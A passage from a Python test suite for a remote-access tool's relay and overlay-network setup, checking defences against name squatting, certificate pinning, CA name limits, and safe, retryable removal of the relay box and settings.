    own = {"id": "o", "name": "node", "dns_label": _label("ragon-").rstrip(".")}
    deleted: list[str] = []
    _squat_setup(monkeypatch, [*PEERS[1:], own, copied])
    _plane(monkeypatch, peers=[*PEERS[1:], own, copied], deleted=deleted)
    RemoteAccess.status()
    line = _warnings(capsys)[0]
    argument = line.split("revoke ")[-1]
    assert RemoteAccess.revoke(argument) == 0
    assert deleted == ["c"]


def test_squatters_without_a_node_id_flags_nothing(monkeypatch):
    _set_up()
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: None))
    assert RemoteAccess.squatters(PEERS, RemoteSettings.read()) == []


# The launcher's Rust tests cannot run on every box; these read the source so the three attacks
# the review of the overlay path found stay refused on any machine that runs the Python suite.
_NODE_RS = pathlib.Path(__file__).resolve().parent.parent / "ragon-rs" / "src" / "node.rs"


def _function_body(source: str, signature: str) -> str:
    start = source.index(signature)
    return source[start : source.index("\n}\n", start)]


def test_a_session_over_the_overlay_is_never_plain_http_to_a_pinned_node() -> None:
    """A relaying peer passes no proof, so the session never goes around the proof and the binding.

    A node at its overlay name goes through ``overlay_primary_session`` (proof, then TLS under the
    pin, for the node and for the primary it follows); any other goes through ``secured`` like a
    LAN node. Neither uses the model URL as it is.
    """
    source = _NODE_RS.read_text(encoding="utf-8")
    # A command and a session that waits for its primary take the same pass over the tiers.
    assert "resolve_host_with(&inputs()" in _function_body(source, "pub async fn resolve_host(")
    assert "session_host_with(look" in _function_body(source, "pub async fn session_host(")
    for way in ("resolve_host_with", "session_host_with"):
        assert "reach(" in _function_body(source, f"async fn {way}<B: Browser>("), way
    body = _function_body(source, "async fn reach<B: Browser>(")
    assert "overlay_primary_session(&crate::auth::system_resolver" in body
    session = _function_body(source, "pub async fn overlay_primary_session(")
    assert session.count("overlay_proven(resolver, home, ") == 2 and "model_url()" not in session
    assert "crate::auth::prove_overlay(resolver" in _function_body(
        source, "async fn overlay_proven("
    )
    assert "secured(node.model_url(), &node).await?" in body
    assert "let host = node.model_url()" not in body


def test_a_failed_overlay_proof_does_not_advise_resetting_the_pin() -> None:
    """Resetting the pin would turn the next try into NoPin, where a squatter could be adopted."""
    source = _NODE_RS.read_text(encoding="utf-8")
    body = _function_body(source, "async fn overlay_proven(")
    assert "Err(proof) =>" in body and "overlay_refusal(node, &proof)" in body
    refusal = _function_body(source, "pub fn overlay_refusal(")
    assert "reset-pin" not in refusal and "did not prove it is" in refusal
    assert "reset-pin" not in body


def test_the_peer_list_hands_the_squatting_warning_to_an_app_that_asks_for_the_user() -> None:
    """The desktop app passes ``--yes`` for the user, and the warning it must show comes from the CLI."""
    source = _NODE_RS.read_text(encoding="utf-8")
    body = _function_body(source, "pub fn peers_json(")
    assert '"warning": OVERLAY_SQUAT_WARNING' in body
    assert "any peer of the network may take a name like this" in source


@pytest.mark.parametrize("name", ["203.0.113.5", "10.0.0.1.", "box.12345"])
def test_setup_inputs_refuses_an_address_as_the_boxs_dns_name(seams, monkeypatch, capsys, name):
    """REMOTE_ACCESS §2: no address is written down, the box's included; a dotted number is not a name."""
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))
    assert RemoteAccess._setup_inputs(name, None, "0.0.0") == (None, 2)
    assert "is not a DNS name" in capsys.readouterr().out


@needs_openssl
def test_the_new_ca_permits_only_the_control_plane_and_the_relay_hosts():
    assert RemoteCertificateAuthority.ensure([BOX, "relay.example.org"])
    for name in (BOX, "relay.example.org"):
        assert RemoteCertificateAuthority.permits(name), name
    for name in (
        "example.org",
        "other.example.org",
        "netbird.selfhosted",
        "ragon-1.netbird.selfhosted",
    ):
        assert not RemoteCertificateAuthority.permits(name), name


def test_a_bundle_carries_the_matrix_ca_and_its_fingerprint(monkeypatch):
    from dreamference.chat.matrix_certificate_authority import MatrixCertificateAuthority
    from dreamference.remote.remote_public_certificate import RemotePublicCertificate

    _set_up()
    monkeypatch.setattr(
        RemoteControlPlane,
        "setup_key",
        classmethod(lambda cls, d, t, n, ephemeral=False: "KEY"),
    )
    RemoteCertificateAuthority.ca_certificate().parent.mkdir(parents=True, exist_ok=True)
    RemoteCertificateAuthority.ca_certificate().write_text("remote ca", encoding="utf-8")
    assert MatrixCertificateAuthority.ensure_ca(["remote-node.example.org"])
    bundle = RemoteAccess.bundle(RemoteSettings.read(), "tok", NODE_ID, "phone")
    assert bundle["matrix_ca"] == MatrixCertificateAuthority.ca_certificate().read_text()
    assert bundle["matrix_ca_fingerprint"] == RemotePublicCertificate.fingerprint(
        MatrixCertificateAuthority.ca_certificate()
    )
    assert len(bundle["matrix_ca_fingerprint"]) == 64


@pytest.mark.skipif(sys.platform != "linux", reason="Linux relay box scripts run GNU tools")
@pytest.mark.parametrize("manager", ["apt-get", "dnf"])
def test_box_remove_fails_and_keeps_manifest_when_package_purge_fails(manager, tmp_path):
    """The real removal script, its system folders moved under `tmp_path` and only stubs to call."""
    root, stubs = tmp_path / "root", tmp_path / "bin"
    stubs.mkdir()
    relay_dir = root / "opt/ragon-relay"
    for folder in (relay_dir, root / "etc/haproxy", root / "etc/systemd/system"):
        folder.mkdir(parents=True)
    manifest = relay_dir / "MANIFEST"
    manifest.write_text("haproxy=installed\n", encoding="utf-8")
    (relay_dir / "netbird-relay").write_text("binary", encoding="utf-8")
    for name in ("grep", "mv", "rm", "find", "flock", "sed"):
        (stubs / name).symlink_to(shutil.which(name))
    quiet = ("systemctl", "sshd", "pkill", "userdel", "ufw", "firewall-cmd", manager)
    for name in quiet:
        (stubs / name).write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        (stubs / name).chmod(0o755)
    script = RemoteBox.remove_script()
    for folder in ("/opt/", "/etc/", "/var/"):
        script = script.replace(folder, f"{root}{folder}")

    def remove():
        return subprocess.run(
            [shutil.which("bash"), "-c", script],
            env={"PATH": str(stubs)},
            capture_output=True,
            text=True,
            check=False,
        )

    (stubs / manager).write_text("#!/bin/sh\nexit 100\n", encoding="utf-8")
    failed = remove()
    assert failed.returncode != 0 and REMOVED_MARK not in failed.stdout, failed.stderr
    assert manifest.read_text(encoding="utf-8") == "haproxy=installed\n"
    assert [path.name for path in relay_dir.iterdir()] == ["MANIFEST"]
    (stubs / manager).write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    retried = remove()
    assert retried.returncode == 0 and REMOVED_MARK in retried.stdout, retried.stderr
    assert not relay_dir.exists()


@pytest.mark.parametrize(
    "tool, body",
    [("mv", "exit 1"), ("sshd", "exit 1"), ("systemctl", '[ "$1" = reload ] && exit 1; exit 0')],
    ids=["config-restore", "sshd-check", "sshd-reload"],
)
def test_box_remove_keeps_manifest_when_a_restore_or_reload_fails(tmp_path, tool, body):
    """A box whose own configuration or SSH server is not back as it was is not reported clean."""
    root, stubs = tmp_path / "root", tmp_path / "bin"
    stubs.mkdir()
    relay_dir = root / "opt/ragon-relay"
    for folder in (relay_dir, root / "etc/haproxy", root / "etc/systemd/system"):
        folder.mkdir(parents=True)
    manifest = relay_dir / "MANIFEST"
    manifest.write_text("haproxy=present\n", encoding="utf-8")
    saved = root / "etc/haproxy/haproxy.cfg.ragon-orig"
    saved.write_text("the box's own", encoding="utf-8")
    for name in ("grep", "mv", "rm", "find", "flock", "sed"):
        (stubs / name).symlink_to(shutil.which(name))

    def stub(name, text):
        (stubs / name).unlink(missing_ok=True)
        (stubs / name).write_text(f"#!/bin/sh\n{text}\n", encoding="utf-8")
        (stubs / name).chmod(0o755)

    for name in ("systemctl", "sshd", "pkill", "userdel", "ufw", "firewall-cmd"):
        stub(name, "exit 0")
    script = RemoteBox.remove_script()
    for folder in ("/opt/", "/etc/", "/var/"):
        script = script.replace(folder, f"{root}{folder}")

    def remove():
        return subprocess.run(
            [shutil.which("bash"), "-c", script],
            env={"PATH": str(stubs)},
            capture_output=True,
            text=True,
            check=False,
        )

    stub(tool, body)
    failed = remove()
    assert failed.returncode != 0 and REMOVED_MARK not in failed.stdout, failed.stderr
    assert manifest.is_file()
    if tool == "mv":
        (stubs / "mv").unlink()
        (stubs / "mv").symlink_to(shutil.which("mv"))
    else:
        stub(tool, "exit 0")
    retried = remove()
    assert retried.returncode == 0 and REMOVED_MARK in retried.stdout, retried.stderr
    assert not relay_dir.exists() and not saved.exists()


def test_status_gives_the_days_of_the_relay_certificate_it_names(monkeypatch, capsys):
    _public_set_up()
    now = datetime.datetime.now(datetime.UTC)
    days = {"relay.crt": 12, "control-plane.crt": 800}
    monkeypatch.setattr(
        RemoteCertificateAuthority,
        "expiry",
        classmethod(lambda cls, c: now + datetime.timedelta(days=days[c.name], hours=1)),
    )
    monkeypatch.setattr(RemoteBox, "unit_states", classmethod(lambda cls, d, ssh_to=None: None))
    monkeypatch.setattr(
        RemoteBox,
        "check_public_port",
        classmethod(lambda cls, d, ca: {"own": "verified", "other": "closed"}),
    )
    monkeypatch.setattr(
        RemotePublicCertificate, "describe", classmethod(lambda cls, c: {"issuer": "x", "days": 63})
    )
    RemoteAccess.status()
    line = next(x for x in capsys.readouterr().out.splitlines() if "(the relay's)" in x)
    assert "valid 12 more days" in line and "remote setup` to reissue" in line, line


def _assert_purge_retry_state(failing, output):
    kept = RemoteSettings.read()
    if failing == "box":
        assert kept is None
        assert [box["dns_name"] for box in RemoteUnfinishedBox.boxes()] == [BOX]
        assert "Run this again when the box answers" in output
    else:
        assert kept is not None, f"retry lost the record for {failing}"
        assert ("hooks_name" in kept) == (failing == "hooks")
        assert "remote remove --purge` again" in output
    # The token goes unless the hooks name still has to be closed with what is here.
    assert (RemoteSettings.read_private("admin-token") is not None) == (failing == "hooks")


@pytest.mark.parametrize("failing", ["box", "stop", "leave", "hooks", "tunnel", "gate"])
def test_a_purge_that_fails_keeps_what_a_second_one_needs(monkeypatch, capsys, failing):
    _set_up()
    if failing in ("gate", "hooks"):
        RemoteSettings.write(RemoteSettings.read() | {"hooks_name": "hooks.example.org"})
    broken = [True]
    boxes = []
    gate = []
    leaves = []

    def works(step):
        return not (broken[0] and failing == step)

    monkeypatch.setattr(RemoteAccess, "_advertise", classmethod(lambda cls, name: None))

    def refresh_gate(cls):
        record = RemoteSettings.read()
        gate.append(works("gate"))
        if failing == "gate" and record is not None:
            assert not record.get("node_peer"), "the gate must drop the departed overlay name"
        return gate[-1]

    monkeypatch.setattr(RemoteAccess, "_refresh_gate_leaf", classmethod(refresh_gate))
    monkeypatch.setattr(
        RemoteBox,
        "remove",
        classmethod(lambda cls, d, ssh_to=None: boxes.append(d) or works("box")),
    )

    def close_hooks(cls):
        record = RemoteSettings.read()
        if record and record.get("hooks_name"):
            assert RemoteSettings.read_private("admin-token") is not None
            if not works("hooks"):
                return 1
            return cls._settle(record, record["hooks_name"])
        return int(not works("hooks"))

    monkeypatch.setattr(RemoteHooks, "off_if_on", classmethod(close_hooks))
    monkeypatch.setattr(RemoteTunnel, "remove", classmethod(lambda cls: None))
    monkeypatch.setattr(
        RemoteTunnel, "state", classmethod(lambda cls: "absent" if works("tunnel") else "active")
    )
    monkeypatch.setattr(RemoteControlPlane, "stop", classmethod(lambda cls: works("stop")))

    def leave(cls, yes):
        leaves.append(works("leave"))
        return leaves[-1]

    monkeypatch.setattr(RemoteNodePeer, "leave", classmethod(leave))
    monkeypatch.setattr(RemoteControlPlane, "remove_proxy", classmethod(lambda cls: None))
    monkeypatch.setattr(RemotePublicCertificate, "remove_timer", classmethod(lambda cls: None))
    assert RemoteAccess.remove(purge=True, yes=True) == 1
    _assert_purge_retry_state(failing, capsys.readouterr().out)
    broken[0] = False
    assert RemoteAccess.remove(purge=True, yes=True) == 0
    assert boxes == [BOX, BOX] and RemoteSettings.read() is None
    assert RemoteUnfinishedBox.boxes() == []
    assert leaves == ([False, True] if failing == "leave" else [True])
    if failing == "gate":
        assert gate == [False, True], "the second purge must retry the gate refresh"
